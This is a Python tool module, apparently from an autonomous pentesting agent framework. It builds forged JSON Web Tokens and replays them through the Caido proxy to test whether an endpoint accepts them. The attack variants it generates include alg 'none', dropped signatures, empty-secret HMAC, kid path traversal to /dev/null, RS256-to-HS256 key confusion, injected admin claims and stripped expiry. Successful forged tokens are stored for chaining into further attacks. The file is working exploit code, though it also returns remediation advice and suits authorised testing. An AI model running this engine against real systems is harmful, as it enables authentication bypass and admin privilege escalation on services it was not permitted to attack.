"""Autonomous JWT Authentication Bypass & Token Forgery Engine.

Executes deterministic differential verification of JWT vulnerabilities:
1. Algorithm "none" attack variations (none, None, NONE) with signature stripping.
2. Signature verification dropping (invalid/corrupted signature acceptance).
3. Null / Empty Secret HMAC-SHA256 signing (process.env.JWT_SECRET="" misconfiguration).
4. Key ID (kid) path traversal to /dev/null with empty HMAC key.
5. RS256 to HS256 algorithm confusion using server public keys.
6. Privilege claim escalation (role: admin, isAdmin: true, sub: admin).
7. Expired token lifetime validation bypass.
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import logging
from typing import Any

from agents import RunContextWrapper, function_tool

from metis.tools.primitives.tools import add_primitive
from metis.tools.proxy import caido_api
from metis.tools.proxy.tools import _ctx_client


logger = logging.getLogger(__name__)

_DEFAULT_PRIVILEGED_CLAIMS: dict[str, Any] = {
    "role": "admin",
    "is_admin": True,
    "isAdmin": True,
    "admin": True,
    "tier": "enterprise",
    "permissions": ["*"],
}

_JWT_COOKIE_NAMES: frozenset[str] = frozenset(
    {
        "jwt",
        "token",
        "access_token",
        "auth_token",
        "authorization",
        "session",
        "id_token",
    }
)


def _b64url_encode(data: bytes | str) -> str:
    raw = data.encode("utf-8") if isinstance(data, str) else data
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def _b64url_decode(data: str) -> bytes:
    padded = data + "=" * (-len(data) % 4)
    return base64.urlsafe_b64decode(padded)


def _extract_jwt_from_headers(
    headers: dict[str, str],
) -> tuple[str | None, str | None, str | None]:
    """Extract (jwt_string, location_type, cookie_key_if_any) from request headers."""
    # 1. Check Authorization header
    auth_header = headers.get("authorization") or headers.get("Authorization") or ""
    if auth_header.strip():
        parts = auth_header.strip().split()
        if len(parts) == 2 and parts[0].lower() == "bearer":
            cand = parts[1].strip()
            if cand.count(".") == 2:
                return cand, "bearer_header", None
        elif auth_header.strip().count(".") == 2:
            return auth_header.strip(), "auth_header", None

    # 2. Check Cookie header
    cookie_str = headers.get("cookie") or headers.get("Cookie") or ""
    if cookie_str:
        for chunk in cookie_str.split(";"):
            if "=" in chunk:
                k, v = chunk.split("=", 1)
                k_clean = k.strip()
                v_clean = v.strip()
                if v_clean.count(".") == 2 and (
                    k_clean.lower() in _JWT_COOKIE_NAMES or "jwt" in k_clean.lower()
                ):
                    return v_clean, "cookie", k_clean

    return None, None, None


def _parse_jwt(
    token: str,
) -> tuple[dict[str, Any], dict[str, Any], str] | None:
    parts = token.strip().split(".")
    if len(parts) != 3:
        return None
    try:
        header = json.loads(_b64url_decode(parts[0]).decode("utf-8", errors="replace"))
        payload = json.loads(_b64url_decode(parts[1]).decode("utf-8", errors="replace"))
        return header, payload, parts[2]
    except Exception:  # noqa: BLE001
        return None


def _sign_hs256(header: dict[str, Any], payload: dict[str, Any], secret: bytes) -> str:
    h_b64 = _b64url_encode(json.dumps(header, separators=(",", ":")))
    p_b64 = _b64url_encode(json.dumps(payload, separators=(",", ":")))
    signing_input = f"{h_b64}.{p_b64}".encode("ascii")
    sig = hmac.new(secret, signing_input, hashlib.sha256).digest()
    sig_b64 = _b64url_encode(sig)
    return f"{h_b64}.{p_b64}.{sig_b64}"


def _build_tampered_jwts(
    token: str,
    custom_claims: dict[str, Any] | None = None,
    public_key_pem: str | None = None,
) -> list[dict[str, Any]]:
    parsed = _parse_jwt(token)
    if parsed is None:
        return []

    orig_header, orig_payload, _ = parsed
    claims_to_inject = dict(_DEFAULT_PRIVILEGED_CLAIMS)
    if custom_claims:
        claims_to_inject.update(custom_claims)

    escalated_payload = dict(orig_payload)
    escalated_payload.update(claims_to_inject)

    variants: list[dict[str, Any]] = []

    # 1. Algorithm "none" variations
    for alg_val in ("none", "None", "NONE"):
        h = dict(orig_header)
        h["alg"] = alg_val
        h_b64 = _b64url_encode(json.dumps(h, separators=(",", ":")))
        p_b64 = _b64url_encode(json.dumps(escalated_payload, separators=(",", ":")))
        # With empty signature (trailing dot)
        variants.append({
            "name": f"alg_{alg_val.lower()}_empty_sig",
            "category": "alg_none",
            "jwt": f"{h_b64}.{p_b64}.",
            "description": f"Algorithm '{alg_val}' with trailing empty signature.",
        })
        # Without trailing dot
        variants.append({
            "name": f"alg_{alg_val.lower()}_no_dot",
            "category": "alg_none",
            "jwt": f"{h_b64}.{p_b64}",
            "description": f"Algorithm '{alg_val}' with omitted signature segment.",
        })

    # 2. Signature verification dropping (junk signature)
    h_orig_b64 = _b64url_encode(json.dumps(orig_header, separators=(",", ":")))
    p_esc_b64 = _b64url_encode(json.dumps(escalated_payload, separators=(",", ":")))
    variants.append({
        "name": "signature_verification_dropped",
        "category": "missing_signature_validation",
        "jwt": f"{h_orig_b64}.{p_esc_b64}.AAAA",
        "description": "Original header with forged payload and invalid signature.",
    })

    # 3. Empty / Null secret HMAC-SHA256 (process.env.JWT_SECRET="" misconfiguration)
    h_hs256 = dict(orig_header)
    h_hs256["alg"] = "HS256"
    variants.append({
        "name": "empty_secret_hmac_sha256",
        "category": "weak_hmac_secret",
        "jwt": _sign_hs256(h_hs256, escalated_payload, b""),
        "description": "HS256 token signed with empty string secret (b'').",
    })

    # 4. Key ID (kid) path traversal to /dev/null
    h_kid_unix = dict(h_hs256)
    h_kid_unix["kid"] = "/dev/null"
    variants.append({
        "name": "kid_path_traversal_dev_null",
        "category": "kid_injection",
        "jwt": _sign_hs256(h_kid_unix, escalated_payload, b""),
        "description": "Key ID set to /dev/null with empty HMAC key.",
    })

    h_kid_rel = dict(h_hs256)
    h_kid_rel["kid"] = "../../../../../dev/null"
    variants.append({
        "name": "kid_relative_traversal",
        "category": "kid_injection",
        "jwt": _sign_hs256(h_kid_rel, escalated_payload, b""),
        "description": "Key ID set to relative path ../../../../../dev/null with empty key.",
    })

    # 5. RS256 to HS256 algorithm confusion
    orig_alg = str(orig_header.get("alg") or "").upper()
    if public_key_pem or orig_alg.startswith("RS"):
        pub_key_bytes = (public_key_pem or "").strip().encode("utf-8")
        if pub_key_bytes:
            variants.append({
                "name": "algorithm_confusion_rs256_to_hs256",
                "category": "algorithm_confusion",
                "jwt": _sign_hs256(h_hs256, escalated_payload, pub_key_bytes),
                "description": (
                    "Token signed with HS256 using server public key string as HMAC secret."
                ),
            })

    # 6. Expiration bypass (remove exp or far future)
    payload_no_exp = dict(orig_payload)
    payload_no_exp.pop("exp", None)
    payload_no_exp.pop("nbf", None)
    h_b64 = _b64url_encode(json.dumps(orig_header, separators=(",", ":")))
    p_no_exp_b64 = _b64url_encode(json.dumps(payload_no_exp, separators=(",", ":")))
    variants.append({
        "name": "expiration_dropped",
        "category": "lifetime_validation",
        "jwt": f"{h_b64}.{p_no_exp_b64}.",
        "description": "Token with exp/nbf claims stripped and empty signature.",
    })

    return variants


def _strip_jwt_from_headers(headers: dict[str, str]) -> dict[str, str]:
    new_h = {
        k: v
        for k, v in headers.items()
        if k.lower() not in ("authorization", "x-access-token", "x-auth-token")
    }
    for c_name in list(new_h.keys()):
        if c_name.lower() == "cookie":
            cookies = [
                c.strip()
                for c in new_h[c_name].split(";")
                if not any(c.strip().lower().startswith(f"{x}=") for x in _JWT_COOKIE_NAMES)
            ]
            if cookies:
                new_h[c_name] = "; ".join(cookies)
            else:
                new_h.pop(c_name, None)
    return new_h


def _inject_jwt_into_headers(
    headers: dict[str, str],
    jwt_str: str | None,
    loc_type: str,
    cookie_key: str | None,
) -> dict[str, str]:
    if jwt_str is None:
        return _strip_jwt_from_headers(headers)

    new_h = dict(headers)
    if loc_type == "bearer_header":
        new_h["Authorization"] = f"Bearer {jwt_str}"
    elif loc_type == "auth_header":
        new_h["Authorization"] = jwt_str
    elif loc_type == "cookie" and cookie_key:
        curr_cookie = new_h.get("Cookie") or new_h.get("cookie") or ""
        cookies_list: list[str] = []
        replaced = False
        for c in curr_cookie.split(";"):
            c_str = c.strip()
            if c_str.startswith(f"{cookie_key}="):
                cookies_list.append(f"{cookie_key}={jwt_str}")
                replaced = True
            elif c_str:
                cookies_list.append(c_str)
        if not replaced:
            cookies_list.append(f"{cookie_key}={jwt_str}")
        new_h["Cookie"] = "; ".join(cookies_list)
    else:
        new_h["Authorization"] = f"Bearer {jwt_str}"

    return new_h


@function_tool(strict_mode=False)
async def test_jwt_vulnerabilities(
    ctx: RunContextWrapper,
    request_id: str,
    jwt_string: str | None = None,
    public_key_pem: str | None = None,
    custom_claims: dict[str, Any] | None = None,
) -> str:
    """Execute deep autonomous testing of JWT authentication vulnerabilities on a captured request.

    Evaluates:
    1. Algorithm 'none' attack variations (none, None, NONE) with signature stripping.
    2. Missing signature verification (arbitrary signature acceptance).
    3. Blank / empty string HMAC-SHA256 secret (process.env.JWT_SECRET="").
    4. Key ID (kid) path traversal to /dev/null with empty HMAC key.
    5. RS256 to HS256 algorithm confusion using server public key.
    6. Privilege claim escalation (role: admin, isAdmin: true).
    7. Expired token lifetime validation bypass.

    Args:
        request_id: Caido request ID of an authenticated request containing a JWT.
        jwt_string: Optional explicit raw JWT string to test against the endpoint.
        public_key_pem: Optional server public key PEM string for RS256->HS256 algorithm confusion.
        custom_claims: Optional dictionary of privileged claims to inject (e.g. {"role": "admin"}).
    """
    client = await _ctx_client(ctx)
    if client is None:
        return json.dumps({"success": False, "error": "Caido client not available in run context"})

    orig = await caido_api.get_request_with_client(client, request_id, part="request")
    if orig is None or orig.request.raw is None:
        return json.dumps({
            "success": False,
            "error": f"Request {request_id} not found in Caido history.",
        })

    raw_str = orig.request.raw.decode("utf-8", errors="replace")
    components = caido_api.parse_raw_request(raw_str)
    full_url = caido_api.full_url_from_components(orig.request, components, {})
    headers = dict(components["headers"])

    # Resolve target JWT
    target_jwt = jwt_string
    loc_type = "bearer_header"
    cookie_key = None
    if not target_jwt:
        found_jwt, loc, ck = _extract_jwt_from_headers(headers)
        target_jwt = found_jwt
        loc_type = loc or "bearer_header"
        cookie_key = ck

    if not target_jwt:
        return json.dumps({
            "success": False,
            "error": (
                f"No JWT found in request {request_id} headers or cookies. "
                "Provide jwt_string explicitly or check request_id."
            ),
        })

    parsed = _parse_jwt(target_jwt)
    if parsed is None:
        return json.dumps({
            "success": False,
            "error": "Failed to parse JWT: token does not have 3 base64url segments.",
        })

    header, payload, _ = parsed

    # 1. Baseline Authenticated Probe (R_auth)
    b_conn, b_raw = caido_api.build_raw_request(
        method=components["method"],
        url=full_url,
        headers=headers,
        body=components["body"],
    )
    base_res = await caido_api.replay_send_raw(client, raw=b_raw, connection=b_conn)
    base_parsed = caido_api.parse_raw_response(base_res.get("response_raw")) or {}
    base_status = int(base_parsed.get("status_code") or 0)
    base_body = str(base_parsed.get("body") or "")

    # 2. Unauthenticated Control Probe (R_anon)
    unauth_headers = _inject_jwt_into_headers(headers, None, loc_type, cookie_key)
    u_conn, u_raw = caido_api.build_raw_request(
        method=components["method"],
        url=full_url,
        headers=unauth_headers,
        body=components["body"],
    )
    unauth_res = await caido_api.replay_send_raw(client, raw=u_raw, connection=u_conn)
    unauth_parsed = caido_api.parse_raw_response(unauth_res.get("response_raw")) or {}
    unauth_status = int(unauth_parsed.get("status_code") or 0)
    unauth_body = str(unauth_parsed.get("body") or "")

    # Rule out public endpoints
    if 200 <= unauth_status < 300 and (
        unauth_body.strip() == base_body.strip() or len(unauth_body) == len(base_body)
    ):
        return json.dumps({
            "success": True,
            "is_vulnerable": False,
            "verdict": "public_endpoint",
            "reason": (
                "Unauthenticated probe returned HTTP 2xx with matching body; "
                "endpoint appears public by design rather than JWT-protected."
            ),
            "baseline_status": base_status,
            "unauth_status": unauth_status,
        }, indent=2)

    # 3. Generate and replay JWT attack suite
    variants = _build_tampered_jwts(target_jwt, custom_claims, public_key_pem)
    successful_probes: list[dict[str, Any]] = []

    for var in variants:
        probe_headers = _inject_jwt_into_headers(headers, var["jwt"], loc_type, cookie_key)
        p_conn, p_raw = caido_api.build_raw_request(
            method=components["method"],
            url=full_url,
            headers=probe_headers,
            body=components["body"],
        )
        p_res = await caido_api.replay_send_raw(client, raw=p_raw, connection=p_conn)
        p_parsed = caido_api.parse_raw_response(p_res.get("response_raw")) or {}
        p_status = int(p_parsed.get("status_code") or 0)
        p_body = str(p_parsed.get("body") or "")

        # A bypass is confirmed if status is 2xx and differs from unauth_status
        if 200 <= p_status < 300 and (
            p_status != unauth_status or (unauth_status in (401, 403) and p_status == 200)
        ):
            successful_probes.append({
                "variant_name": var["name"],
                "category": var["category"],
                "description": var["description"],
                "forged_jwt": var["jwt"],
                "status_code": p_status,
                "length": int(p_parsed.get("length") or 0),
                "request_id": p_res.get("request_id"),
                "body_snippet": p_body[:200],
            })

    is_vulnerable = len(successful_probes) > 0

    if is_vulnerable:
        # Record primitive for chaining
        top_probe = successful_probes[0]
        add_primitive(
            primitive_type="leaked_token",
            value=str(top_probe["forged_jwt"]),
            source_surface=full_url,
            description=(
                f"JWT forgery vulnerability via {top_probe['variant_name']} "
                f"({top_probe['category']})"
            ),
            http_exchange_id=top_probe.get("request_id"),
        )

    return json.dumps(
        {
            "success": True,
            "is_vulnerable": is_vulnerable,
            "endpoint": full_url,
            "original_algorithm": header.get("alg"),
            "token_claims": list(payload.keys()),
            "baseline_status": base_status,
            "unauth_status": unauth_status,
            "total_variants_tested": len(variants),
            "successful_bypasses_count": len(successful_probes),
            "successful_bypasses": successful_probes,
            "http_exchange_ids": [
                base_res.get("request_id"),
                unauth_res.get("request_id"),
                *(p["request_id"] for p in successful_probes if p.get("request_id")),
            ],
            "remediation": (
                "1. Enforce strict cryptographic algorithm allowlisting (reject 'none' algorithm). "
                "2. Ensure JWT verification secrets are never empty strings or public keys. "
                "3. Validate 'kid' parameter strictly against a whitelist of known key IDs."
            )
            if is_vulnerable
            else "JWT signature and algorithm verification appear properly enforced.",
        },
        indent=2,
    )
